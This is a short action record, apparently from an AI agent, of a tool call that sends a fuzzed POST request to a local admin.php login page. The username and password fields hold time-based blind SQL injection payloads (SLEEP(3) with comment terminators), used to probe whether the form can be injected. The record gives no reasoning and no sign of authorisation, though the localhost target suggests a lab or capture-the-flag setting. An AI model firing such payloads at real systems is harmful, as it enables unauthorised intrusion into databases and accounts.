# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{list::row(x|x|' OR SLEEP(3)-- -|x' AND SLEEP(3)-- -)}}","username":"{{list::row(admin' AND SLEEP(3)-- -|admin' AND SLEEP(3)#|admin|admin)}}"},"fuzztag":true,"max-requests":4,"method":"POST","timeout":20,"url":"http://127.0.0.1:32949/admin.php"},"identifier":"blind_sqli_time_test"}
```

